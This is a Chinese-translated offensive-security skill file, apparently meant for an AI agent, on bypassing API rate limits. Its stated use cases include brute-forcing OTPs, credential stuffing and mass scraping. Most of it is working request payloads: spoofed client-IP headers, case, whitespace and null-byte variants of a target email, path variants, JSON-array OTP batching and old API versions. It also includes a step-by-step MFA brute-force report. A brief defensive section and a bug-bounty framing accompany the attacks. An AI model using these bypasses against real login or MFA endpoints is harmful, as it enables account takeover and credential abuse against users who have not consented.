---
name: api-rate-limit-bypass-techniques
title: API 速率限制绕过技术
description: 识别并利用 API 速率限制执行中的缺陷。当在密码暴力破解、OTP 验证、凭据填充或枚举攻击期间遇到 HTTP 429 Too Many Requests 错误时使用本技能。这些绕过手段利用 IP 伪造、参数操纵与边界场景的应用逻辑。
platforms: [all]
severity_hint: 按实际影响评估（原难度：intermediate）
tags: [rate-limiting, bypass, waf, brute-force, otp-bypass, api-security, bug-hunting]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/api-security/api-rate-limit-bypass-techniques/SKILL.md
license: Apache-2.0
author: CyberSkills-Elite
---

# API 速率限制绕过技术

## 使用场景
- 在尝试暴力破解 4 位或 6 位短信/邮件 OTP（一次性密码），但服务器在 5 次尝试后阻断访问时。
- 在对受基于 IP 的速率限制严格保护的登录门户进行凭据填充时（例如每个 IP 地址每分钟 10 次登录）。
- 在触及配额上限之前，从公共 API 端点抓取大量数据时。


## 前置条件
- 漏洞赏金项目授权的范围与目标 URL
- 已配置浏览器代理的 Burp Suite Professional（或 Community）
- 熟悉 OWASP Top 10 与常见 Web 漏洞类别
- 用于模糊测试与枚举的 SecLists 字典

## 工作流程

### 阶段 1：绕过基于 IP 的速率限制

```text
# 概念：WAF（Web 应用防火墙）通常依据客户端 IP 地址进行限制。
# 如果我们能利用可信的代理元数据头部伪造 IP 地址，WAF 可能会记录
# 伪造的 IP 而非我们的真实 IP，从而可以无限次重置计数器。

# 1. 触发阻断（HTTP 429 Too Many Requests）
# 2. 使用 Burp Intruder Payload 添加/迭代这些 HTTP 头部（例如随机 IP 列表）：

X-Forwarded-For: 12.12.12.12
X-Forwarded-Host: 12.12.12.12
X-Client-IP: 12.12.12.12
X-Remote-IP: 12.12.12.12
X-Remote-Addr: 12.12.12.12
X-Originating-IP: 12.12.12.12
True-Client-IP: 12.12.12.12

# 3. 执行：如果在注入新 IP 后服务器返回 HTTP 200 OK，
# 说明你已成功绕过基于 IP 的限制。自动化地为每个请求注入随机 IP。
```

### 阶段 2：绕过基于账户的限制器（路径/JSON 操纵）

```json
# 概念：如果速率限制器通过追踪特定标识符（电子邮件或用户名）而非 IP 地址来工作，
# 我们必须对标识符做“恰到好处”的改动，使 WAF 将其登记为
# 新的缓存键，但后端数据库查询仍然命中同一个用户。

# 尝试 1：大小写敏感性（通常 WAF 区分大小写，而数据库不区分）
POST /login
{"email": "admin@target.com"} # 尝试 5 次后被封锁
{"email": "AdMiN@target.com"} # WAF 看到新字符串并放行。后端数据库忽略大小写并校验密码。

# 尝试 2：空白字符与空字节
{"email": "admin@target.com "} # 追加一个空格（被后端 Trim 掉）
{"email": "admin@target.com%00"}

# 尝试 3：路径操纵（如果端点是 /api/v1/login）
POST /api/v1/login
POST /api/v1/login/
POST /api/v1//login
POST /api/v1/login?random=123
POST /api/v1/.../login
```

### 阶段 3：数组 Payload 绕过（JSON 批量提交）

```json
# 概念：许多 API 使用框架（如 Spring Boot、Express 或 Rails）编写，
# 这些框架接受 JSON 输入参数为数组而非字符串。

# 缺陷：速率限制器只检查单次 HTTP 请求，将其计为“1 次尝试”。
# 后端则遍历该数组，并在单次请求中测试所有变量。

# 1. 被阻断的标准请求：
POST /validate-otp
{"otp": "1234"}

# 2. 数组 Payload（在 1 次请求中测试 100 个 OTP）：
POST /validate-otp
{"otp": ["1234", "1235", "1236", "1237", ..., "9999"]}

# 如果服务器返回成功，说明后端遍历了数组，完美绕过了 5 次尝试的 WAF 限制器！
```

### 阶段 4：API 版本降级

```text
# 概念：开发者对 `/api/v3/login` 施加了严格的 Cloudflare 速率限制。
# 他们常常忘记把这些特定的 WAF 规则应用到 `/api/v1/login` 或移动端端点。

# 操作：更改 URI 路径。
POST /api/v1/login
# 或者以移动端子域为目标：
POST /api/mobile/login
Host: m.target.com
```

#### 决策点 🔀
```mermaid
flowchart TD
    A[遭遇 HTTP 429 状态] --> B{WAF 正在追踪什么？}
    B -->|客户端 IP 地址| C[注入 X-Forwarded-For 头部]
    B -->|目标 ID / Email| D[注入空格、大小写切换与路径修饰符]
    D --> E{绕过是否成功？}
    C --> E
    E -->|否| F[尝试数组 Payload 批量提交 `[user1, user2]`]
    E -->|是| G[通过 Burp Intruder 自动化利用]
    F -->|被完全阻断| H[测试已废弃的 /v1/ API 端点]
```


## 🔵 蓝队检测与防御
- **纵深防御计数**：速率限制必须同时追踪 IP 地址与特定的被请求实体（例如在验证数据库之前，先在高速 Redis 缓存中严格针对 `user_id` 记录追踪失败尝试）。
- **严格的头部校验**：不要盲目信任任意互联网流量提供的 `X-Forwarded-For` 或 `Client-IP` 头部。只从可信边缘负载均衡器的 TCP socket 元数据中提取真实客户端 IP。
- **严格的类型检查**：动态校验传入的 JSON Payload。如果端点期望 `otp` 参数为字符串，则以 `HTTP 400 Bad Request` 严格拒绝提交数组表示 `[]` 的请求。

## 关键概念
| 概念 | 描述 |
|---------|-------------|
| 速率限制（Rate Limiting） | 一种限制网络流量的策略，约束客户端在特定时间范围内重复执行某个动作的频率 |
| OTP | 一次性密码（One-Time Password）；用于验证资产所有权的数字或字母数字代码。由于其长度较短（4-6 位），一旦速率限制失效，它们极易受到暴力破解 |
| X-Forwarded-For | 一种事实上的标准头部，用于标识通过 HTTP 代理或负载均衡器连接到 Web 服务器的客户端来源 IP 地址 |

## 输出格式
```
漏洞赏金报告：WAF 速率限制规避导致账户接管
=====================================================================
漏洞：通过头部操纵绕过速率限制
严重程度：高（CVSS 7.5）
目标：POST /api/v2/auth/mfa/verify

描述：
多因素认证（MFA）端点受到速率限制器保护，在 5 次失败的 6 位 OTP 尝试后返回 `HTTP 429 Too Many Requests` 响应。然而，该限制仅监视客户端提供的 `X-Forwarded-For` HTTP 头部，未能在账户层面追踪失败次数。

通过使用 Burp Intruder 以及一个在每次请求时轮换随机生成 IP 地址的 `X-Forwarded-For` 头部脚本，攻击者可以提交无限次暴力破解请求。由于 6 位 PIN 只有 1,000,000 种组合，攻击者可以在约 24 小时内系统性地暴力破解受害者的 MFA token。

复现步骤：
1. 发起登录流程并到达 MFA 验证步骤。
2. 拦截 MFA 提交请求。
3. 添加 `X-Forwarded-For: 1.1.1.1` 头部。
4. 将请求发送至 Burp Intruder。配置 payload 1 迭代 '100000' 至 '999999'。配置 payload 2 迭代随机 IP 地址，每次请求生成新字符串。
5. 发起攻击。观察持续的 `HTTP 401 Unauthorized` 响应，且未触发 `HTTP 429` 阻断，直至提交了有效 token。

影响：
MFA 防线的严重失效，允许通过自动化暴力破解实现完全绕过。
```


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- OWASP：[API4:2023 Unrestricted Resource Consumption](https://owasp.org/API-Security/editions/2023/en/0x11-i4-unrestricted-resource-consumption/)
- PayloadAllTheThings：[Race Condition & Rate Limiting Bypasses](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Race%20Condition)
- HackTricks：[Rate Limit Bypass Bounties](https://book.hacktricks.xyz/pentesting-web/rate-limit-bypass)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/api-security/api-rate-limit-bypass-techniques/SKILL.md)
> 作者：CyberSkills-Elite；许可证：Apache-2.0
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
